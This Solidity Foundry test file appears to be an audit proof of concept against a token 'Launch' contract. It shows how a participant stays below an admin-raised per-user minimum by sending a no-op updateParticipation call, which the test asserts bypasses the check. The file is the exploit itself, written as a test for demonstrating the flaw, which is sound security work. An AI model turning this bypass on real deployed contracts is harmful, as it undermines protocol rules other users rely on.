// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "forge-std/Test.sol";

contract Exploit_191_L09_r1 is ExhibitHarness {
    bytes32 internal constant USER_ID = keccak256("attackerUser");
    bytes32 internal constant PART_ID = keccak256("attackerPart");
    bytes32 internal constant NEW_PART_ID = keccak256("attackerPart2");
    uint256 internal constant AMOUNT = 1000e18;
    uint256 internal constant NEW_MIN = 2000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _participateAs(user1, PART_ID, USER_ID, AMOUNT);
        _raiseMin(NEW_MIN);
        _attemptNoopUpdate(user1, PART_ID, USER_ID, AMOUNT);

        assertLt(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID),
            NEW_MIN,
            "user should remain below raised minimum"
        );
    }

    function _participateAs(address user, bytes32 partId, bytes32 userId, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _raiseMin(uint256 newMin) private {
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.minTokenAmountPerUser = newMin;
        _updateLaunchGroupSettings(settings);
    }

    function _attemptNoopUpdate(address user, bytes32 prevId, bytes32 userId, uint256 amount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: NEW_PART_ID,
            userId: userId,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (req, sig));

        vm.startPrank(user);
        bool ok = _bypass("updateParticipation below minTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
    }
}
